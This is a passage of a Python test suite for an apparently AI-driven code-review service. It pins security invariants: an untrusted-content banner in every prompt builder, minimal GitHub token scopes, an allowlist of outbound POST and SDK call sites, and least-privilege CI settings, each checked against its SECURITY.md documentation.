        dockerfile.split("RUN apt-get update", 1)[1]
        .split("\nRUN ", 1)[0]
        .split("\n\n", 1)[0]
    )
    assert "rm -rf /var/lib/apt/lists/* /var/cache/apt/archives/*" in apt_run


def test_verify_prompt_carries_untrusted_banner():
    from engine.verify import VERIFY_SYSTEM

    assert BANNER in VERIFY_SYSTEM.lower()


def test_every_builder_emits_banner_in_messages():
    """Not just the constants: the built system+user messages for
    every builder must carry the banner somewhere, so a builder that
    drops/replaces the system prompt fails too."""
    from engine import prompt as prompt_mod
    from engine.verify import build_verify_messages

    files = [{"path": "src/a.py", "patch": "@@ -1 +1 @@\n+x"}]

    def _has_banner(messages) -> bool:
        return any(BANNER in str(m.get("content", "")).lower() for m in messages)

    builders = {
        "build_verify_messages": lambda: build_verify_messages(
            {"title": "t", "files": files}, []
        ),
    }
    # Derive the prompt-module builders from the module (#848) instead of
    # hardcoding them, so a new version (v16 was the one that drifted)
    # is guarded the moment it exists. Only the call shapes differ:
    # build_messages_expert needs a category.
    for name in _BUILDER_NAMES:
        fn = getattr(prompt_mod, name)
        if name == "build_messages_expert":
            builders[name] = lambda fn=fn: fn("t", "b", files, "correctness")
        else:
            builders[name] = lambda fn=fn: fn("t", "b", files)
    missing = [name for name, build in builders.items() if not _has_banner(build())]
    # Every expert category, not just one representative:
    for category in prompt_mod.EXPERT_SYSTEMS:
        if not _has_banner(prompt_mod.build_messages_expert("t", "b", files, category)):
            missing.append(f"expert:{category}")
    assert not missing, f"builders whose messages lack the banner: {missing}"


# ── 6. Token scopes stay at the documented minimum ──────────────────

# Documented minimum (SECURITY.md / #596): GitHub installation tokens
# request ONLY contents:read + pull_requests:write. GitLab uses an
# operator-provisioned instance token (no in-code scope request);
# documented expectation: a read/write_api token scoped to the
# projects Pascal serves, never an admin token. See SECURITY.md.
_ALLOWED_TOKEN_PERMISSIONS = {"contents": "read", "pull_requests": "write"}


def test_installation_token_requests_only_minimum_permissions(tmp_path, monkeypatch):
    """installation_token must request exactly the documented
    permission set — a scope addition (workflows:write,
    administration:write, ...) breaks this test until justified in
    docs AND here."""
    import json as _json
    from datetime import datetime, timedelta, timezone

    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa

    from delivery import github as gh

    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    key_path = tmp_path / "app.pem"
    key_path.write_bytes(
        key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
    )
    expiry = (datetime.now(timezone.utc) + timedelta(hours=1)).isoformat()

    class _FakeResponse:
        # HTTPResponse.read(n) semantics: chunked short reads, b"" at
        # EOF — the bounded reader loops on them (github._read_bounded).
        def __init__(self):
            self._body = _json.dumps({"token": "tok", "expires_at": expiry}).encode()
            self._offset = 0

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def read(self, size=-1):
            if size is None or size < 0:
                out, self._body = self._body[self._offset :], b""
                return out
            out = self._body[self._offset : self._offset + size]
            self._offset += len(out)
            return out

    captured: dict = {}

    class _FakeOpener:
        def open(self, request, timeout=None):
            captured["url"] = request.full_url
            captured["data"] = request.data
            captured["method"] = request.get_method()
            return _FakeResponse()

    monkeypatch.setattr(gh.urllib.request, "build_opener", lambda *_: _FakeOpener())
    app = gh.GitHubApp(app_id="12345", private_key_path=str(key_path))
    token = app.installation_token(42)
    assert token == "tok"
    assert captured["method"] == "POST"
    assert captured["url"].endswith("/app/installations/42/access_tokens")
    body = _json.loads(captured["data"].decode())
    assert body.get("permissions") == _ALLOWED_TOKEN_PERMISSIONS, body


def test_security_doc_python_pin_matches_dockerfile_2208():
    """Regression #2208: SECURITY.md advertised a Python 3.12 image pin
    while the Dockerfile shipped python:3.15-slim, and CI only tests
    3.12. The doc must name the Dockerfile's tag and say CI runs 3.12."""
    security = (ROOT / "SECURITY.md").read_text(encoding="utf-8")
    dockerfile = (ROOT / "Dockerfile").read_text(encoding="utf-8")
    match = re.search(r"^FROM python:([0-9.]+)-slim@sha256:", dockerfile, re.M)
    assert match, "Dockerfile must pin python by digest"
    tag = f"{match.group(1)}-slim"
    assert tag in security, f"SECURITY.md must name the shipped image pin {tag}"
    ci = (ROOT / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8")
    ci_versions = set(re.findall(r'python-version:\s*"([0-9.]+)"', ci))
    assert ci_versions, "ci.yml must declare python-version"
    for version in ci_versions:
        assert f"run on Python {version}" in security, (
            f"SECURITY.md must state the CI-tested Python version {version}"
        )
    assert "Python 3.12 pinned" not in security


def test_gitlab_token_expectation_documented():
    """The GitLab side has no in-code scope request (operator token);
    the SECURITY.md expectation must stay documented so a future
    scope mechanism is added against a written baseline."""
    security = (ROOT / "SECURITY.md").read_text(encoding="utf-8")
    # #1557: the `or "api"` fallback matched unrelated text, so deleting
    # the documented scope expectation stayed green.
    assert "read/write_api" in security
    assert "GitLab" in security


# ── 1b. SDK chat-completions POSTs (#886) ─────────────────────────────
# The dominant per-review model call is not a raw `_http("POST", ...)`
# site: it is `client.chat.completions.create(...)` from the OpenAI
# SDK, POSTing to the configured route endpoint. The raw-HTTP scanner
# above structurally cannot see it, so SECURITY.md's "only POSTs"
# sentence previously omitted the main model traffic entirely while
# claiming this file pins the allowlist. These tests pin the SDK
# sites by exact count (legacy chat + budgeted route in
# engine/client.py), and pin SECURITY.md's list to name them.
_PINNED_SDK_CHAT_COMPLETIONS_CREATE: dict[str, int] = {
    # engine/client.py: legacy chat() retry loop + _call_budgeted_route.
    "engine/client.py": 2,
}
# #1655: every SDK resource `.create(...)` call site in the review path,
# not just chat.completions. A future `client.batches.create(...)` would
# submit billed batches bypassing engine/batch.py's O_EXCL claim (the
# SECURITY.md never-two-submissions invariant) while a chat-only pin
# stayed green. Pin the full set by (file, count); today it is exactly
# the two chat.completions sites.
_PINNED_SDK_CREATE: dict[str, int] = {
    "engine/client.py": 2,
}


def _sdk_create_sites(tree: ast.AST) -> list[int]:
    """Linenos of `….chat.completions.create(...)` call sites.

    Structural (AST), so comments/docstrings mentioning the shape
    never count, and quote style cannot blind the scan."""
    sites: list[int] = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call) or not isinstance(node.func, ast.Attribute):
            continue
        if node.func.attr != "create":
            continue
        completions = node.func.value
        if (
            isinstance(completions, ast.Attribute)
            and completions.attr == "completions"
            and isinstance(completions.value, ast.Attribute)
            and completions.value.attr == "chat"
        ):
            sites.append(node.lineno)
    return sites


def test_only_pinned_sdk_chat_completions_sites_exist():
    """Every `chat.completions.create` call site in the review path
    must be a pinned SDK POST to the configured route endpoint. A new
    site (or a removed one) fails here until someone deliberately
    re-pins the count with justification in the same PR."""
    problems = []
    seen_by_file: dict[str, list[int]] = {}
    for path in _source_files():
        tree = ast.parse(_read(path), filename=str(path))
        sites = _sdk_create_sites(tree)
        if sites:
            seen_by_file[str(path.relative_to(ROOT))] = sites
    for rel, pinned in _PINNED_SDK_CHAT_COMPLETIONS_CREATE.items():
        seen = seen_by_file.get(rel, [])
        if len(seen) != pinned:
            problems.append(
                f"{rel}: {len(seen)} chat.completions.create site(s) at {seen}, "
                f"pinned {pinned}"
            )
    for rel, sites in seen_by_file.items():
        if rel not in _PINNED_SDK_CHAT_COMPLETIONS_CREATE:
            problems.append(
                f"{rel}:{sites}: chat.completions.create site(s) in a file "
                "with no pin — add a justified entry to "
                "_PINNED_SDK_CHAT_COMPLETIONS_CREATE"
            )
    assert not problems, "\n".join(sorted(problems))


def _sdk_any_create_sites(tree: ast.AST) -> list[int]:
    """Linenos of every `….create(...)` attribute call site (any SDK
    resource: chat.completions, batches, embeddings, files, images,
    audio, moderations, ...). Structural, so prose mentions never count."""
    sites: list[int] = []
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.Call)
            and isinstance(node.func, ast.Attribute)
            and node.func.attr == "create"
        ):
            sites.append(node.lineno)
    return sites


def test_only_pinned_sdk_create_sites_exist():
    """Regression #1655: every SDK `.create` POST — not only
    chat.completions — must be pinned by (file, count). A new
    `client.batches.create(...)` / `client.embeddings.create(...)` (or
    any other resource) fails here until deliberately re-pinned, so
    billed batch submission cannot bypass engine/batch.py's O_EXCL
    claim unnoticed."""
    problems = []
    seen_by_file: dict[str, list[int]] = {}
    for path in _source_files():
        tree = ast.parse(_read(path), filename=str(path))
        sites = _sdk_any_create_sites(tree)
        if sites:
            seen_by_file[str(path.relative_to(ROOT))] = sites
    for rel, pinned in _PINNED_SDK_CREATE.items():
        seen = seen_by_file.get(rel, [])
        if len(seen) != pinned:
            problems.append(
                f"{rel}: {len(seen)} SDK .create site(s) at {seen}, pinned {pinned}"
            )
    for rel, sites in seen_by_file.items():
        if rel not in _PINNED_SDK_CREATE:
            problems.append(
                f"{rel}:{sites}: SDK .create site(s) in a file with no pin — "
                "add a justified entry to _PINNED_SDK_CREATE"
            )
    assert not problems, "\n".join(sorted(problems))


def test_sdk_create_scanner_catches_non_chat_resources():
    """Regression #1655: the resource-agnostic scanner must catch the
    resources the old chat-only predicate missed (batches, embeddings,
    files, images, audio, moderations), while `.create()` on a
    non-Attribute callable stays out."""
    import ast as _ast

    tree = _ast.parse(
        """
client.batches.create(input=[])
client.embeddings.create(input="x")
client.files.create(file=f)
client.images.generate()
client.audio.speech.create(input="x")
client.moderations.create(input="x")
client.chat.completions.create(model="m")
"""
    )
    assert len(_sdk_any_create_sites(tree)) == 6
    assert _sdk_create_sites(tree) == [8]


def test_post_scanner_catches_urllib_implicit_posts_1654():
    """Regression #1654: Request(url, data=...) and urlopen(url, data=...)
    default to POST with no "POST" literal; the scanner missed both."""
    import ast as _ast

    caught = _ast.parse(
        """
import urllib.request
urllib.request.Request("https://x.test/items", data=b"x")
urllib.request.Request("https://x.test/items", b"x")
urllib.request.urlopen("https://x.test/items", data=b"x")
Request("/a", data=b"y")
urlopen("/b", b"y")
"""
    )
    sites = _post_call_sites(caught)
    assert len(sites) == 5, sites
    assert all(
        url.startswith(("https://x.test/items", "/a", "/b")) for _, url, _ in sites
    )

    # GET controls stay out of the POST set.
    get_only = _ast.parse(
        """
import urllib.request
urllib.request.Request("https://x.test/items")
urllib.request.Request("https://x.test/items", data=None)
urllib.request.Request("https://x.test/items", data=None, b=None)
urllib.request.Request("https://x.test/items", data=b"x", method="GET")
urllib.request.urlopen("https://x.test/items")
"""
    )
    assert _post_call_sites(get_only) == []

    # An explicit literal POST method is still caught (already by the
    # "POST" literal arm) and dynamic-method wrappers are caller-checked.
    with_method = _ast.parse(
        """
import urllib.request
urllib.request.Request("https://x.test/items", data=b"x", method="POST")
urllib.request.Request("/dynamic", data=payload, method=method)
"""
    )
    sites2 = _post_call_sites(with_method)
    assert [u for _, u, _ in sites2] == ["https://x.test/items"], sites2


def test_security_md_lists_sdk_chat_completions_post():
    """SECURITY.md's POST inventory must name the SDK
    chat-completions POST to the configured route endpoint — the
    dominant per-review model call — alongside the raw-HTTP POSTs
    this file's allowlist pins, or a reader auditing egress from
    SECURITY.md misses the main model traffic entirely (#886)."""
    security = (ROOT / "SECURITY.md").read_text(encoding="utf-8")
    assert "chat.completions.create" in security
    assert "configured route endpoint" in " ".join(security.split())


def test_ci_smoke_healthz_curls_bypass_proxy():
    """Regression #882: both CI docker-smoke probes curled
    http://127.0.0.1:8765/healthz without --noproxy; on a proxied
    (e.g. self-hosted) runner http_proxy reroutes the loopback probe
    and the job goes red against a healthy container. Every curl to
    the loopback healthz in the CI workflow must carry
    --noproxy "127.0.0.1", mirroring delivery/entrypoint.sh and the
    Dockerfile HEALTHCHECK (#701/#531 twins)."""
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    curls = [
        line.strip()
        for line in ci.splitlines()
        if "curl" in line and "127.0.0.1" in line and "healthz" in line
    ]
    assert curls, "expected at least one CI smoke healthz curl"
    for line in curls:
        assert '--noproxy "127.0.0.1"' in line, line


def test_ci_docker_smoke_waits_and_asserts_container_running_1616():
    """Regression #1616: the docker smoke could pass before the
    entrypoint spawned its worker, so a worker-only startup crash shipped
    green. The smoke must wait a settle period, assert the container is
    still Running, and only then make the final health probe."""
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    marker = "Boot image as non-root until healthy"
    assert marker in ci
    smoke = ci.split(marker, 1)[1].split("\n  test:", 1)[0]
    # Bounded poll (not one fixed sleep) checking the container state
    # repeatedly before the final health probe.
    assert "for i in $(seq 1 10)" in smoke
    assert "{{.State.Running}}" in smoke
    assert smoke.index("for i in $(seq 1 10)") < smoke.index("{{.State.Running}}")
    assert smoke.index("{{.State.Running}}") < smoke.rindex("healthz")


def test_ci_smoke_healthz_curls_are_bounded():
    """Regression #330: the CI docker smoke-test curl calls had no
    --max-time, so an accepted-but-silent listener hung until the
    15-minute job timeout instead of failing in ~30s. Every healthz
    curl in the workflow must bound the request."""
    import re

    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    curls = [
        line.strip()
        for line in ci.splitlines()
        if "curl" in line and "127.0.0.1" in line and "healthz" in line
    ]
    assert len(curls) == 2, curls
    for line in curls:
        match = re.search(r"--max-time\s+([0-9]+(?:\.[0-9]+)?)", line)
        assert match is not None, line
        assert float(match.group(1)) > 0


def test_review_md_lint_docs_match_provisioned_tooling_1582():
    """Regression #1582: REVIEW.md must not claim ruff is absent from the
    dev venv or name black as a lint tool; ruff from requirements-dev is
    what CI enforces."""
    review = (ROOT / "REVIEW.md").read_text(encoding="utf-8")
    # Negative claims only: the wording of the lint bullet is free to
    # change, but it must not regress to the stale claims.
    assert "not installed in this venv" not in review
    assert "(black/ruff)" not in review.lower()
    # The provisioned tooling must match CI and requirements-dev (derived
    # from those files, not from REVIEW.md wording).
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    for command in ("ruff check .", "ruff format --check ."):
        assert command in ci, f"ci.yml lacks the documented lint command {command!r}"
    dev = (ROOT / "requirements-dev.txt").read_text(encoding="utf-8")
    dev_packages = {
        line.split("#", 1)[0]
        .strip()
        .split("=", 1)[0]
        .split(">", 1)[0]
        .split("<", 1)[0]
        .strip()
        .lower()
        for line in dev.splitlines()
    }
    assert "ruff" in dev_packages
    # If the doc claims black is not used, requirements-dev must indeed
    # not provision it.
    if "black" in review.lower():
        assert "black" not in dev_packages


def test_ci_workflow_least_privilege_permissions_and_checkout_256():
    """Regression #256: ci.yml declared no permissions (inheriting the
    repo default token scope) and checkout persisted GITHUB_TOKEN into
    .git/config in jobs that install and run PR code."""
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    lines = ci.splitlines()
    # Top-level (column 0) permissions block granting contents: read only.
    # A job-level block would override it, so it must be the only one.
    blocks = [line for line in lines if line.strip().startswith("permissions:")]
    assert blocks == ["permissions:"]
    p_idx = lines.index("permissions:")
    assert lines[p_idx + 1].strip() == "contents: read"
    # Every checkout step disables credential persistence.
    checkout_indices = [
        i for i, line in enumerate(lines) if "actions/checkout@" in line
    ]
    assert len(checkout_indices) >= 3
    for i in checkout_indices:
        step = []
        for line in lines[i + 1 :]:
            if not line.strip() or line.lstrip().startswith("- "):
                break
            step.append(line.strip())
        assert "persist-credentials: false" in step, lines[i]


def test_security_md_lists_redelivery_post():
    """Regression #1449: SECURITY.md's exhaustive POST inventory
    omitted the redelivery POST its own capability allowlist pins
    (scripts/redeliver.py)."""
    security = (ROOT / "SECURITY.md").read_text(encoding="utf-8")
    flat = " ".join(security.split())
    # Derive the endpoint from the capability allowlist itself (#1449
    # Pascal review): if scripts/redeliver.py's allowed POSTs change,
    # the doc must name the same path, not a hand-copied literal.
    redeliver_posts = _ALLOWED_POSTS["scripts/redeliver.py"]
    assert redeliver_posts
    for endpoint in sorted(redeliver_posts):
        assert endpoint in flat
    assert "scripts/redeliver.py" in flat


def test_ci_test_job_pins_node_for_index_html_probes_1559():
    """Regression #1559: seven copy-script probes in test_index_html.py
    shell out to `node` and skip wholesale when it is missing. The CI
    test job set up only Python, relying on runner-image trivia for
    node; it must pin actions/setup-node at a full SHA and a node
    version so the probes run by contract, not by accident."""
    import re

    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    test_job = ci.split("\n  test:\n", 1)[1]
    pins = re.findall(r"uses:\s*actions/setup-node@([0-9a-f]{40})\s*#\s*v\S+", test_job)
    assert pins, "CI test job must pin actions/setup-node at a full commit SHA"
    assert re.search(r"node-version:\s*['\"]?[\d.]+", test_job), (
        "CI test job must pin a node-version for the index.html probes"
    )


def test_post_scan_ignores_request_names_that_are_not_urllibs():
    """Only urllib's Request/urlopen POST implicitly when given data."""
    for source in (
        "from flask import Request\nRequest(u, data=b)",
        "def urlopen(u, data): ...\nurlopen(u, data=b)",
    ):
        assert _post_call_sites(ast.parse(source)) == []
    for source in (
        "from urllib.request import Request\nRequest(u, data=b)",
        "import urllib.request\nurllib.request.urlopen(u, b)",
    ):
        assert len(_post_call_sites(ast.parse(source))) == 1
